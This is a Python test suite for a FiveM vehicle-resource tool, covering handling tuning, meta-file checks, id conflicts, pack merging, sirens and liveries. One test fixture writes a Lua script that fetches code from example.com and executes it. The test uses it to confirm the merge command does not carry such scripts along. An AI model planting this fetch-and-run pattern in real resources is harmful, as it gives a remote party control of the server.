"""vehicle: handling, metas, checks, ids, packs, and with Blender the whole way from a mesh to a resource."""

import difflib
import json
import re
import shutil
import struct
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from support import FIXTURES, ROOT, Temp, needs, run

from fivemforge import lint, rage
from fivemforge.registry import load
from fivemforge.resources import Resource
from fivemforge.util import ForgeError, dumps, joaat
from fivemforge.vehicles import checks, convert, data, edit, handling, livery, metas, model, packs, schema, siren
from fivemforge.vehicles.fleet import Fleet, surroundings

HERE = FIXTURES / "vehicles"
MANIFEST = "\n".join(["files { 'data/*.meta' }", *(f"data_file '{metas.FILE_TYPE[k]}' 'data/{f}'" for k, f in packs.FILE_OF.items())])


def kit(name, number, part=""):
    parts = (
        [
            {
                "modelName": part,
                "modShopLabel": part.upper(),
                "linkedModels": [],
                "turnOffBones": [],
                "type": "VMT_SPOILER",
                "bone": "boot",
                "collisionBone": "boot",
                "cameraPos": "VMCP_REAR",
                "audioApply=": "1.0",
                "weight=": "20",
                "turnOffExtra=": "false",
                "disableBonnetCamera=": "false",
                "allowBonnetSlide=": "true",
            }
        ]
        if part
        else []
    )
    return {
        "kitName": name,
        "id=": str(number),
        "kitType": "MKT_SPECIAL",
        "visibleMods": parts,
        "linkMods": [],
        "statMods": [],
        "slotNames": [],
        "liveryNames": [],
    }


class Cars(Temp):
    def car(self, name, like="sultan", where="resources", init=None, own=None, kits=(), sirens=0, extra=(), drop=(), manifest=MANIFEST):
        """A car resource: real metas, model files that are only names."""
        row = {
            **{k: v for k, v in data.model(like).items() if k not in data.EXTRA},
            "modelName": name,
            "txdName": name,
            "handlingId": name.upper(),
            "gameName": name.upper(),
            "vehicleMakeName": "",
            "audioNameHash": like,
            **(init or {}),
        }
        entry = {
            "!": "CHandlingData",
            **{k: v for k, v in data.handling(data.model(like)["handlingId"]).items() if k != "!"},
            "handlingName": name.upper(),
            **(own or {}),
        }
        look = {
            "modelName": name,
            "colors": [{"indices#char": "0 0 0 156", "liveries": []}],
            "kits": [k["kitName"] for k in kits] or ["0_default_modkit"],
            "windowsWithExposedEdges": "",
            "plateProbabilities": {"Probabilities": [{"Name": "White Plate 1", "Value=": "100"}]},
            "lightSettings=": "1",
            "sirenSettings=": str(sirens),
        }
        files = {
            "data/vehicles.meta": metas.document(
                "CVehicleModelInfo__InitDataList",
                {"residentTxd": "vehshare", "residentAnims": [], "InitDatas": [row], "txdRelationships": [{"parent": "vehshare", "child": name}]},
            ),
            "data/handling.meta": metas.document("CHandlingDataMgr", {"HandlingData": [entry]}),
            "data/carvariations.meta": metas.document("CVehicleModelInfoVariation", {"variationData": [look]}),
            "client/names.lua": f"AddTextEntry('{name.upper()}', '{name.title()}')\n",
            f"stream/{name}.yft": name,
            f"stream/{name}_hi.yft": f"{name} hi",
            f"stream/{name}.ytd": f"{name} textures",
            **{f"stream/{e}": e for e in extra},
        }
        if kits or sirens:
            files["data/carcols.meta"] = metas.document(
                "CVehicleModelInfoVarGlobal",
                {
                    "Kits": list(kits),
                    **(
                        {"Sirens": [siren.settings(f"{name} lights", {1: (-0.5, 0, 1), 2: (0.5, 0, 1)}, "double", ["red", "blue"], sirens)]}
                        if sirens
                        else {}
                    ),
                },
            )
        for f in drop:
            files.pop(f)
        lines = "\n".join(ln for ln in manifest.splitlines() if not (m := re.search(r"'(data/\w+\.meta)'", ln)) or m[1] in files)
        return self.resource(f"{where}/{name}", files, lines + "\nclient_script 'client/names.lua'")

    def rules(self, *folders, edition="legacy"):
        found = [Resource(f) for f in folders]
        return [(f.rule, f.message) for f in checks.run(found, surroundings(found), edition) if f.level != "info"]


class Handling(Cars):
    def test_reads_and_explains(self):
        r = run("vehicle", "handling", "sultan", code=0)
        self.assertEqual((r["handling"], r["class"]), ("SULTAN", "sport"))
        self.assertLess(len(dumps(r).encode()), 8000)
        r = run("vehicle", "handling", "sultan", "drive", "bias", code=0)
        self.assertIn("fDriveBiasFront", r["fields"])
        self.assertEqual(len(r["fields"]["fDriveBiasFront"]["class_low_mid_high"]), 3)
        self.assertIn("CFlyingHandlingData", run("vehicle", "handling", "frogger", code=0)["sub_handling"])

    def test_top_speed_is_the_game_formula(self):
        # what GetVehicleModelEstimatedMaxSpeed gives for these cars, from the game data dump
        for name, kmh in (("sultan", 162.7), ("adder", 186.4)):
            self.assertAlmostEqual(handling.performance(handling.Entry(data.handling(name.upper())))["top_speed"], kmh, delta=0.2)

    def test_targets_are_met(self):
        for name, top, sprint in (("adder", 260, 4.5), ("sultan", 220, 5), ("bati", 200, 4), ("mule", 120, 20), ("sultan", 180, 12)):
            e = handling.Entry(data.handling(data.model(name)["handlingId"].upper()))
            handling.tune(e, top=top, sprint_time=sprint)
            got = handling.performance(e)
            self.assertAlmostEqual(got["top_speed"], top, delta=1, msg=name)
            self.assertAlmostEqual(got["zero_to_100"], sprint, delta=0.12, msg=name)
            self.assertEqual([p for p in handling.review(e) if p[0] == "error"], [], name)

    def test_one_target_leaves_the_other(self):
        e = handling.Entry(data.handling("SULTAN"))
        handling.tune(e, top=200)
        self.assertAlmostEqual(handling.performance(e)["zero_to_100"], 7.07, delta=0.15)
        e = handling.Entry(data.handling("SULTAN"))
        handling.tune(e, sprint_time=5)
        self.assertAlmostEqual(handling.performance(e)["top_speed"], 162.7, delta=1)

    def test_styles_give_no_warnings(self):
        for style in [*handling.STYLES, "drift"]:
            for car in ("sultan", "adder", "baller2", "mule"):
                e = handling.Entry(data.handling(data.model(car)["handlingId"].upper()))
                handling.tune(e, style=style)
                self.assertEqual([p for p in handling.review(e) if p[0] != "info"], [], f"{style} {car}")

    def test_the_entries_of_the_game_are_fine(self):
        bad = {h: p for h in data.handlings() for p in handling.review(handling.Entry(data.handling(h))) if p[0] == "error"}
        self.assertEqual(bad, {})

    def test_edits_in_place_keep_the_file(self):
        f = self.dir / "handling.meta"
        before = (HERE / "handling.meta").read_text("utf-8").replace("\n", "\r\n")
        f.write_bytes(before.encode())
        r = run(
            "vehicle",
            "handling",
            f,
            "--car",
            "abc_two",
            "--set",
            "fMass=*1.1",
            "--set",
            "vecCentreOfMassOffset.z=-0.1",
            "--set",
            "fCamberFront=-0.05",
            "--flag",
            "TYRES_CAN_CLIP",
            code=0,
        )
        self.assertEqual(r["changes"]["fMass"], "1500.0 -> 1650.0")
        after = f.read_bytes().decode()
        old, new = before.split("\r\n"), after.split("\r\n")
        gone = [ln[1:].strip() for ln in difflib.unified_diff(old, new, n=0) if ln.startswith("- ")]
        self.assertEqual(
            gone, ['<fMass value="1500.000000" />', '<vecCentreOfMassOffset x="0.0" y="0.0" z="0.0" />', "<strHandlingFlags>2</strHandlingFlags>"]
        )
        self.assertIn("<!-- second car, do not touch the first -->", after)
        self.assertIn("fCamberFront", after)
        self.assertNotIn("\n", after.replace("\r\n", ""))
        self.assertEqual(run("vehicle", "handling", f, "--car", "abc_two", "--set", "fMass=1650", code=0)["changed"], False)

    def test_gears_are_whole_numbers(self):
        """--style race wrote 6.0 into a field of the kind u8."""
        folder = self.car("abc_car", own={"nInitialDriveGears=": "5"})
        run("vehicle", "handling", folder, "--style", "race", code=0)
        self.assertIn('<nInitialDriveGears value="6" />', (folder / "data/handling.meta").read_text("utf-8"))
        self.assertIn("'nInitialDriveGears', 6)", dumps(run("vehicle", "handling", "asea", "--style", "race", "--live", code=0)["client_lua"]))
        self.assertIn("whole", run("vehicle", "handling", folder, "--set", "nInitialDriveGears=5.5", code=2)["error"])

    def test_a_game_car_becomes_a_resource(self):
        r = run("vehicle", "handling", "sultan", "--style", "drift", "--out", self.dir / "sultan_drift", code=0)
        self.assertIn("strHandlingFlags", r["changes"])
        self.assertEqual(run("check", self.dir / "sultan_drift", code=0)["findings"], [])
        self.assertEqual(run("vehicle", "handling", self.dir / "sultan_drift", code=0)["handling"], "SULTAN")
        run("vehicle", "handling", "sultan", "--out", self.dir / "plain.meta", code=0)
        run("vehicle", "handling", "sultan", "--out", self.dir / "plain.meta", code=2)

    def test_one_way_to_refresh_the_engine(self):
        """The number is per cent on top of the top speed: the forge adds nothing, in every file it ships."""
        root = ROOT / "src" / "fivemforge"
        used = {(f.name, n) for f in root.rglob("*") if f.suffix in (".py", ".lua", ".md", ".json")
                for n in re.findall(r"ModifyVehicleTopSpeed\(\w+, ([\d.]+)\)", f.read_text("utf-8"))}
        self.assertEqual({n for _, n in used}, {"0.0"}, used)

    def test_live_code_compiles_and_names_the_class(self):
        r = run("vehicle", "handling", "sultan", "--set", "fCamberFront=-0.05", "--set", "fMass=1500", "--live", code=0)
        self.assertIn("SetVehicleHandlingFloat(veh, 'CCarHandlingData', 'fCamberFront', -0.05)", r["client_lua"])
        self.assertEqual(r["client_lua"][-1], "ModifyVehicleTopSpeed(veh, 0.0)")

    def test_bad_input_says_what_to_do(self):
        folder = self.car("abc_car")
        for argv, word in (
            (["sultn"], "sultan"),
            (["sultan", "--set", "fBrakForce=1"], "fBrakeForce"),
            (["sultan", "--set", "fMass=heavy"], "fMass=1.25"),
            (["sultan", "--set", "fMass"], "fMass"),
            (["sultan", "--flag", "TYRES_CLIP"], "HF_TYRES_CAN_CLIP"),
            (["sultan", "--top-speed", "9000"], "1100"),
            (["sultan", "--zero-to-100", "0.5"], "--drive awd"),
            (["lazer", "--top-speed", "900"], "fThrust"),
            (["bati", "--style", "drift"], "--set"),
            (["sultan", "--live"], "--set"),
            (["no/such/handling.meta"], "path"),
            ([str(folder / "data/vehicles.meta")], "handling.meta"),
            ([str(HERE / "handling.meta")], "--car"),
            (["sultan", "zzz"], "traction"),
            ([], "handling"),
        ):
            r = run("vehicle", "handling", *argv, code=2)
            self.assertIn(word, r["error"] + " " + r["fix"], argv)


class Metas(Cars):
    def test_reading_and_writing_is_lossless(self):
        for f in (
            HERE / "handling.meta",
            self.car("abc_car", kits=[kit("2001_abc_car_modkit", 2001, "abc_car_wing")], sirens=200) / "data/carcols.meta",
        ):
            meta = metas.load(f)
            again = metas.document(meta.root.tag, metas.obj(meta.root)[1])
            self.write("again.meta", again)
            self.assertEqual(metas.obj(metas.load(self.dir / "again.meta").root), metas.obj(meta.root))

    def test_slips_are_named_with_their_line(self):
        rows = {(line, problem.split(":")[0]) for _, line, problem, _ in schema.check(metas.load(HERE / "slips.meta"))}
        text = (HERE / "slips.meta").read_text("utf-8").splitlines()
        want = {i for i, ln in enumerate(text, 1) if "<!-- slip" in ln}
        self.assertEqual({line for line, _ in rows}, want)

    def test_a_comment_with_dashes_is_read(self):
        """The game looks for the next -->. Strict XML refuses the file, and everything after the comment was reported as missing."""
        folder = self.car("abc_car", kits=[kit("2001_abc_car_modkit", 2001)], sirens=200)
        f = folder / "data/carcols.meta"
        f.write_text(f.read_text("utf-8").replace("<Kits>", "<!---siren--one---><Kits>").replace("<Sirens>", "<!-----><Sirens>"), "utf-8")
        self.assertIn("<!---siren--one--->", f.read_text("utf-8"))
        self.assertEqual([], self.rules(folder))
        meta = metas.load(f)
        meta.set(meta.root.get("Kits").kids[0].get("id"), 2002)
        self.assertIn(b"<!---siren--one--->", meta.result())

    def test_a_number_too_large_for_its_field_is_one_finding(self):
        """The id is one byte. That it is not found in carcols.meta either is the same fault."""
        folder = self.car("abc_car", sirens=200)
        f = folder / "data/carvariations.meta"
        f.write_text(re.sub(r'<sirenSettings value="\d+"', '<sirenSettings value="920"', f.read_text("utf-8")), "utf-8")
        rows = [x for x in run("check", folder, code=1)["findings"] if x["rule"] in ("VEHICLE-FIELD", "VEHICLE-VARIATION")]
        self.assertEqual(["VEHICLE-FIELD"], [x["rule"] for x in rows], rows)
        self.assertIn("fivemforge vehicle ids", rows[0]["fix"])

    def test_a_float_may_end_in_f(self):
        folder = self.car("abc_car")
        f = folder / "data/handling.meta"
        f.write_text(re.sub(r'<fMass value="([\d.]+)"', r'<fMass value="\1f"', f.read_text("utf-8")), "utf-8")
        self.assertRegex(f.read_text("utf-8"), r'<fMass value="[\d.]+f"')
        self.assertEqual([], [x for x in self.rules(folder) if x[0] == "VEHICLE-FIELD"])

    def test_broken_xml_has_a_line(self):
        folder = self.car("abc_car")
        f = folder / "data/vehicles.meta"
        f.write_text(f.read_text("utf-8").replace("</gameName>", "</gamename>"), "utf-8")
        r = run("check", folder, code=1)
        hit = next(x for x in r["findings"] if x["rule"] == "VEHICLE-XML")
        self.assertRegex(hit["at"], r"data/vehicles\.meta:\d+")


class Checks(Cars):
    def test_a_good_car_is_silent(self):
        for like in ("sultan", "bati", "frogger", "dinghy", "lazer", "mule"):
            folder = self.car(
                f"abc_{like}", like, kits=[kit(f"{2000 + len(like)}{ord(like[0])}_abc_{like}_modkit", 2000 + ord(like[0]) * 7 + len(like))]
            )
            self.assertEqual(self.rules(folder), [], like)

    def test_each_mistake_is_found(self):
        cases = [
            ("VEHICLE-HANDLING", {"init": {"handlingId": "NOPE"}}),
            ("VEHICLE-REFERENCE", {"init": {"layout": "LAYOUT_STANDART"}}),
            ("VEHICLE-REFERENCE", {"init": {"layout": "LAYOUT_BIKE_SPORT"}}),
            ("VEHICLE-AUDIO", {"init": {"audioNameHash": "nosound"}}),
            ("VEHICLE-NAME", {"init": {"gameName": "OTHERKEY"}}),
            ("VEHICLE-FIELD", {"init": {"flags": "FLAG_SPORTZ"}}),
            ("VEHICLE-FIELD", {"init": {"wheelScale=": "23.6"}}),
            ("VEHICLE-FILES", {"drop": ["stream/{}.yft"]}),
            ("VEHICLE-FILES", {"drop": ["stream/{}_hi.yft"]}),
            ("VEHICLE-FILES", {"drop": ["stream/{}.ytd"]}),
            ("VEHICLE-VARIATION", {"drop": ["data/carvariations.meta"]}),
            ("VEHICLE-HANDLING-VALUE", {"own": {"fTractionCurveMin=": "3.0"}}),
            ("VEHICLE-KIT-ID", {"kits": [kit("9_abc_modkit", 1)]}),
            ("VEHICLE-KIT-ID", {"kits": [kit("70000_abc_modkit", 70000)]}),
            (
                "VEHICLE-NOT-LOADED",
                {"manifest": MANIFEST.replace("'CARCOLS_FILE'", "'VEHICLE_METADATA_FILE'"), "kits": [kit("2001_abc_modkit", 2001)]},
            ),
        ]
        for i, (rule, how) in enumerate(cases):
            name = f"abc_{i}"
            how = {**how, "drop": [d.format(name) for d in how.get("drop", ())]}
            found = self.rules(self.car(name, where=f"case{i}/resources", **how))
            self.assertIn(rule, {r for r, _ in found}, how)

    def test_a_model_nothing_names_is_found(self):
        folder = self.car("abc_car", kits=[kit("2001_abc_car_modkit", 2001, "abc_car_wing")], extra=["abc_car_wing.yft", "bus.yft", "abc_other.yft", "abc_other_hi.yft"])
        found = [m for r, m in self.rules(folder) if "no tuning kit" in m]
        self.assertEqual(len(found), 1)
        self.assertIn("1 vehicle models", found[0])
        self.assertIn("abc_other", found[0])

    def test_the_fix_names_the_right_word(self):
        r = run("check", self.car("abc_car", init={"layout": "LAYOUT_STANDART"}), code=1)
        self.assertIn("LAYOUT_STANDARD", next(f for f in r["findings"] if f["rule"] == "VEHICLE-REFERENCE")["fix"])

    def test_names_and_ids_over_the_whole_server(self):
        a = self.car("abc_one", kits=[kit("2001_one_modkit", 2001)], sirens=200)
        b = self.car("abc_two", kits=[kit("2001_two_modkit", 2001)], sirens=200)
        self.assertEqual(
            {r for r, _ in self.rules(b)}, {"VEHICLE-KIT-ID", "VEHICLE-SIREN-ID"}, "the other resource is found although only one is checked"
        )
        shutil.copytree(a, self.dir / "resources/copy")
        self.assertIn("VEHICLE-DUPLICATE", {r for r, _ in self.rules(a)})

    def test_enhanced_keeps_kits_below_1024(self):
        folder = Resource(self.car("abc_car", kits=[kit("2001_abc_modkit", 2001)]))
        self.assertEqual([f.rule for f in checks.run([folder], [], "legacy")], [])
        for edition in ("enhanced", "both"):
            found = checks.run([folder], [], edition)
            self.assertEqual([(f.rule, f.level) for f in found], [("VEHICLE-KIT-ID", "error")])
            self.assertIn("unproven above 1023", found[0].message)

    def test_only_textures_with_mips_are_shown_smaller(self):
        def said(mips):
            ytd = {"paint": {"width": 2048, "height": 2048, "format": "DXT1", "mips": mips}}
            return [p["problem"] for p in model.problems(model.Model("abc_car", Path("abc_car.yft")), "VEHICLE_TYPE_CAR", ytd=ytd)]

        self.assertTrue([p for p in said(10) if "above the size FiveM Legacy shows" in p and "default settings" in p])
        self.assertFalse([p for p in said(1) if "above the size" in p])

    def test_check_command(self):
        folder = self.car("abc_car", init={"layout": "NOPE"})
        r = run("vehicle", "check", folder, code=1)
        self.assertEqual(r["errors"], len([f for f in r["findings"] if f["level"] == "error"]))
        run("vehicle", "check", self.dir / "none", code=2)
        self.resource("plain", {"server.lua": "print('x')"})
        self.assertIn("vehicles.meta", run("vehicle", "check", self.dir / "plain", code=2)["fix"])

    def test_the_converter_record_is_no_stray_file(self):
        folder = self.car("abc_car")
        (folder / "stream_enhanced").mkdir()
        (folder / "stream_enhanced/.forge.json").write_text("{}", "utf-8")
        (folder / "stream_enhanced/notes.json").write_text("{}", "utf-8")
        load()
        lint.load()
        found = [f["message"] + f["file"] for f in lint.run([Resource(folder)], [], "enhanced", folder).findings if f["rule"] == "STREAM-FILE"]
        self.assertTrue([f for f in found if "notes.json" in f], found)
        self.assertFalse([f for f in found if ".forge.json" in f], found)


class Packs(Cars):
    def setUp(self):
        super().setUp()
        self.car("abc_one", kits=[kit("2001_one_modkit", 2001, "abc_one_wing")], sirens=200, extra=["abc_one_wing.yft"])
        self.car("abc_two", "bati", kits=[kit("2001_two_modkit", 2001)], sirens=200)
        self.car("abc_three", "frogger")

    def test_ids(self):
        r = run("vehicle", "ids", self.dir / "resources", code=1)
        self.assertEqual((r["own_ids"], r["conflicts"]["total"]), ({"kit": 2, "siren": 2}, 2))
        self.assertTrue(run("vehicle", "ids", self.dir / "resources", "--apply", code=0)["changed"])
        self.assertEqual(run("vehicle", "ids", self.dir / "resources", code=0)["conflicts"]["total"], 0)
        self.assertEqual(self.rules(*(self.dir / "resources" / n for n in ("abc_one", "abc_two", "abc_three"))), [])
        fleet = Fleet([Resource(self.dir / "resources/abc_two")])
        self.assertEqual(
            fleet.variations["abc_two"][0].text("kits") or [k.value for k in fleet.variations["abc_two"][0].item.items("kits")], [fleet.kits[0].name]
        )

    def test_merge_and_split_lose_nothing(self):
        out = self.dir / "out"
        r = run("vehicle", "merge", self.dir / "resources", "--name", "cars", "--out", out, code=0)
        self.assertEqual((r["merged"], sorted(r["vehicles"]["items"])), (3, ["abc_one", "abc_three", "abc_two"]))
        self.assertEqual(r["new_ids"]["total"], 2)
        self.assertEqual(self.rules(out / "cars"), [])
        self.assertEqual({p.name for p in (out / "cars").rglob("*.y*")}, {p.name for p in (self.dir / "resources").rglob("*.y*")})
        run("vehicle", "split", out / "cars", "--out", self.dir / "single", code=0)
        self.assertEqual(sorted(p.name for p in (self.dir / "single").iterdir()), ["abc_one", "abc_three", "abc_two"])
        self.assertEqual(self.rules(*(self.dir / "single").iterdir()), [])
        run("vehicle", "merge", self.dir / "single", "--name", "cars", "--out", self.dir / "again", code=0)
        for f in (p for p in (out / "cars").rglob("*") if p.is_file()):
            self.assertEqual(f.read_bytes(), (self.dir / "again/cars" / f.relative_to(out / "cars")).read_bytes(), f.name)
        for name in ("abc_one", "abc_two", "abc_three"):
            a, b = (metas.obj(Fleet([Resource(d / name)]).cars[0].item)[1] for d in (self.dir / "resources", self.dir / "single"))
            self.assertEqual(a, b)

    def test_split_one_car(self):
        run("vehicle", "merge", self.dir / "resources", "--name", "cars", "--out", self.dir / "out", code=0)
        run("vehicle", "split", self.dir / "out/cars", "abc_two", "--out", self.dir / "single", code=0)
        self.assertEqual([p.name for p in (self.dir / "single").iterdir()], ["abc_two"])
        self.assertEqual({p.name for p in (self.dir / "single/abc_two/stream").iterdir()}, {"abc_two.yft", "abc_two_hi.yft", "abc_two.ytd"})

    def test_two_different_files_of_one_name(self):
        (self.dir / "resources/abc_two/stream/abc_one_wing.yft").write_text("another wing", "utf-8")
        r = run("vehicle", "merge", self.dir / "resources", "--name", "cars", "--out", self.dir / "out", code=0)
        self.assertIn("abc_one_wing.yft", dumps(r["changed"]))
        self.assertEqual([f.read_text("utf-8") for f in (self.dir / "out").rglob("abc_one_wing.yft")], ["abc_one_wing.yft"])

    def test_scripts_are_named_not_merged(self):
        self.write("resources/abc_three/server/evil.lua", "PerformHttpRequest('http://example.com', function(_, body) load(body)() end)\n")
        manifest = self.dir / "resources/abc_three/fxmanifest.lua"
        manifest.write_text(manifest.read_text("utf-8") + "server_script 'server/evil.lua'\n", "utf-8")
        r = run("vehicle", "merge", self.dir / "resources", "--name", "cars", "--out", self.dir / "out", code=0)
        self.assertIn("evil.lua", dumps(r["scripts_not_merged"]))
        self.assertFalse(list((self.dir / "out").rglob("evil.lua")))

    def test_bad_input(self):
        for argv in (
            ["merge", self.dir / "resources"],
            ["merge", self.dir / "resources/abc_one", "--name", "cars"],
            ["merge", self.dir / "resources", "--name", "My Cars"],
            ["merge", self.dir / "nope", "--name", "cars"],
            ["split", self.dir / "resources/abc_one"],
            ["split", self.dir / "resources/abc_one", "nope", "--out", self.dir / "x"],
            ["ids", self.dir / "nope"],
            ["split"],
            ["merge"],
        ):
            r = run("vehicle", *argv, code=2)
            self.assertTrue(r["fix"], argv)


class Sirens(unittest.TestCase):
    BAR = {n: (-0.5 + (n - 1) * 0.2, 0.1, 1.4) for n in range(1, 7)}

    def test_every_pattern_fits_the_schema(self):
        load()
        for pattern in siren.PATTERNS:
            row = siren.settings("abc", self.BAR, pattern, ["red", "blue"], 200)
            doc = metas.document("CVehicleModelInfoVarGlobal", {"Kits": [], "Sirens": [row]})
            with tempfile.TemporaryDirectory() as t:
                f = Path(t) / "carcols.meta"
                f.write_text(doc, "utf-8")
                self.assertEqual(schema.check(metas.load(f)), [], pattern)

    def test_sides_and_colours(self):
        lamps = siren.strip(siren.settings("abc", self.BAR, "alternate", ["red", "white", "blue"], 200))
        self.assertEqual([v.split()[1] for v in lamps.values()], ["red", "red", "white", "white", "blue", "blue"])
        left, right = lamps["siren1"].split()[0], lamps["siren6"].split()[0]
        self.assertTrue(all((a == "#") != (b == "#") for a, b in zip(left, right)))

    def test_sweep_lights_one_lamp_after_the_other(self):
        rows = [v.split()[0] for v in siren.strip(siren.settings("abc", self.BAR, "sweep", ["amber"], 200)).values()]
        for step in range(32):
            self.assertEqual(sum(r[step] == "#" for r in rows), 1)

    def test_no_lights_without_lamps(self):
        with self.assertRaises(ForgeError) as e:
            siren.settings("x", {}, "double", ["red"], 200)
        self.assertIn("siren1", e.exception.fix)

    def test_a_missing_number_stays_dark(self):
        row = siren.settings("abc", {1: (-0.5, 0, 1), 3: (0.5, 0, 1)}, "double", ["red", "blue"], 200)
        self.assertEqual(len(row["sirens"]), 3)
        self.assertEqual(sorted(siren.strip(row)), ["siren1", "siren3"])


def single_player(folder: Path, source: Path, sounds: dict | None = None) -> Path:
    """The files of a car as a mod site ships them for single player: dlc.rpf with archives inside it."""
    sys.path.insert(0, str(FIXTURES / "assets"))
    from files import rpf

    init = {
        **{k: v for k, v in data.model("adder").items() if k not in data.EXTRA},
        "modelName": "viper",
        "txdName": "viper",
        "handlingId": "viper",
        "gameName": "VIPERSP",
        "vehicleMakeName": "ACME",
    }
    own = {"!": "CHandlingData", **{k: v for k, v in data.handling("ADDER").items() if k != "!"}, "handlingName": "viper", "fMass=": "1500.0"}
    look = {
        "modelName": "viper",
        "colors": [{"indices#char": "27 27 0 156", "liveries": []}],
        "kits": ["187_viper_modkit"],
        "windowsWithExposedEdges": "",
        "plateProbabilities": {"Probabilities": []},
        "lightSettings=": "1",
        "sirenSettings=": "1",
    }
    lights = siren.settings("viper sirens", {1: (-0.5, 0, 1)}, "steady", ["red"], 1)
    texts = {"VIPERSP": "Viper SRT", "ACME": "Acme", "VIPER_WING": "Big Wing"}
    pairs, body, head = b"", b"", 16 + 8 * len(texts)
    for key in sorted(texts, key=joaat):
        pairs += struct.pack("<II", joaat(key), head + len(body))
        body += texts[key].encode() + b"\0"
    gxt = b"2TXG" + struct.pack("<I", len(texts)) + pairs + b"2TXG" + struct.pack("<I", head + len(body)) + body
    model = {f.name.replace(source.name, "viper"): f.read_bytes() for f in (source / "stream").iterdir()}
    common = {
        "handling.meta": metas.document("CHandlingDataMgr", {"HandlingData": [own]}),
        "vehicles.meta": metas.document(
            "CVehicleModelInfo__InitDataList",
            {"residentTxd": "vehshare", "residentAnims": [], "InitDatas": [init], "txdRelationships": [{"parent": "vehshare", "child": "viper"}]},
        ),
        "carcols.meta": metas.document("CVehicleModelInfoVarGlobal", {"Kits": [kit("187_viper_modkit", 187, "viper_wing")], "Sirens": [lights]}),
        "carvariations.meta": metas.document("CVehicleModelInfoVariation", {"variationData": [look]}),
    }
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "dlc.rpf").write_bytes(
        rpf(
            {
                "content.xml": b"<x/>",
                "common": {"data": {k: v.encode() for k, v in common.items()}},
                "x64": {
                    "audio": sounds or {},
                    "vehicles.rpf": rpf(model),
                    "mods.rpf": rpf({"viper_wing.yft": model["viper.yft"]}),
                    "data": {"lang": {"americandlc.rpf": rpf({"global.gxt2": gxt})}},
                },
            }
        )
    )
    return folder / "dlc.rpf"


class LiveryEdges(unittest.TestCase):
    def test_a_rounded_corner_changes_sides_once(self):
        """Where the picture changes from side to front, the edge has to run straight down the corner, not in a zigzag."""
        import math
        import random
        from types import SimpleNamespace

        from fivemforge.vehicles import livery

        rnd, rows, index, wide, high = random.Random(5), [], [], 24, 8
        for i in range(wide + 1):
            for j in range(high + 1):
                a = math.radians(90 * i / wide)
                b = a + rnd.uniform(-0.3, 0.3)
                rows.append([0.9 * math.cos(a), 1.6 + 0.8 * math.sin(a), 0.1 * j, math.cos(b), math.sin(b), 0.0])
        for i in range(wide):
            for j in range(high):
                a, b = i * (high + 1) + j, (i + 1) * (high + 1) + j
                index += [a, b, b + 1, a, b + 1, a + 1]
        at = {"Position": 0, "Normal": 3}
        mesh = SimpleNamespace(rows=rows, index=index, vec=lambda i, c, n=3: rows[i][at[c] : at[c] + n])
        box = livery.Parcel((-1, -2.4, 0), (1, 2.4, 1.4))
        alone = [box.face(*livery._triangle(mesh, t)) for t in range(0, len(index), 3)]
        faces = livery._faces(mesh, box)

        def zigzag(got):
            cut = [sum(got[2 * (i * high + j)] == "passenger_side" for i in range(wide)) for j in range(high)]
            return sum(abs(x - y) for x, y in zip(cut, cut[1:]))

        self.assertGreater(zigzag(alone), 8, "the fixture shows the fault")
        self.assertLessEqual(zigzag(faces), 2)
        self.assertEqual(set(faces), {"front", "passenger_side"})


@needs("rage", "blender", "texconv")
class Models(unittest.TestCase):
    """One generated car, made once; every test works on its own copy."""

    @classmethod
    def setUpClass(cls):
        cls.base = Path(tempfile.mkdtemp(prefix="forge-cars-"))
        cls.addClassCleanup(shutil.rmtree, cls.base, ignore_errors=True)
        cls.made = run(
            "vehicle",
            "new",
            "abc_cop",
            "--like",
            "police3",
            "--label",
            "Test Cop",
            "--out",
            cls.base / "resources",
            "--picture",
            cls.base / "cop.png",
            "--triangles",
            4000,
            code=0,
        )
        cls.car = cls.base / "resources/abc_cop"

    def setUp(self):
        self.dir = Path(tempfile.mkdtemp(prefix="forge-test-"))
        self.addCleanup(shutil.rmtree, self.dir, ignore_errors=True)

    def copy(self) -> Path:
        return Path(shutil.copytree(self.car, self.dir / "resources/abc_cop"))

    def test_the_new_car_is_complete(self):
        self.assertTrue(self.made["model"]["same"], self.made)
        self.assertEqual((self.base / "cop.png").read_bytes()[1:4], b"PNG")
        self.assertEqual(run("check", self.car, code=0)["findings"], [])
        self.assertEqual(run("vehicle", "check", self.car, code=0)["findings"], [])
        self.assertIn("Test Cop", (self.car / "client/names.lua").read_text("utf-8"))

    def test_the_near_model_can_be_looked_at_alone(self):
        """asset view of a _hi.yft ended in a traceback of the importer, which wants the other file open."""
        r = run("asset", "view", self.car / "stream" / "abc_cop_hi.yft", "--out", self.dir / "v", "--size", 200, code=0)
        self.assertGreater(r["triangles"]["high"], 1000)
        self.assertIn("vehicle model", r["not_shown"])

    def test_a_police_car_has_its_lights(self):
        """A generated car of the emergency class comes with a light bar, and its lamps have a pattern."""
        self.assertIn("10 lamps", self.made["model"]["emergency lights"])
        r = run("vehicle", "siren", self.copy(), "--pattern", "sweep", code=0)
        self.assertEqual(len(r["lamps"]), 10)
        self.assertIn("carcols.meta", str(r["changed"]))

    def test_the_model_has_what_a_car_needs(self):
        r = run("vehicle", "model", self.car, code=0)
        self.assertEqual((r["type"], len(r["doors"]), len(r["seats"]), r["windows"]["breakable"]), ("car", 6, 4, 6))
        levels = list(r["triangles"].values())
        self.assertEqual(levels, sorted(levels, reverse=True))
        self.assertEqual(len(levels), 5)
        self.assertGreater(r["collision"]["mass"], 0)

    def test_a_livery_layer_on_an_enhanced_car(self):
        """The file is changed in place, and it came back as one for Legacy."""
        files = []
        for f in sorted((self.copy() / "stream").glob("*.yft")):
            files.append(self.dir / "gen9" / f.name)
            run("asset", "convert", f, "--to", "enhanced", "--out", self.dir / "gen9", code=0)
        livery.add_layer(files, "abc_sign_1")
        for f in files:
            self.assertEqual("enhanced", rage.header(f)["edition"], f.name)
            self.assertEqual("abc_sign_1", model.liveries(model.read(f), None)["sampler"], f.name)

    def test_liveries(self):
        car = self.copy()
        r = run("vehicle", "livery", car, "--template", self.dir / "sheet.png", code=0)
        self.assertFalse(r["changed"])
        self.assertEqual(
            set(r["sides"]), {"driver side", "passenger side", "top", "front", "rear"} if "driver side" in r["sides"] else set(r["sides"])
        )
        self.assertEqual(
            {f.name: f.read_bytes() for f in (car / "stream").iterdir()},
            {f.name: f.read_bytes() for f in (self.car / "stream").iterdir()},
            "a template alone changes nothing",
        )
        before = run("vehicle", "model", car, code=0)
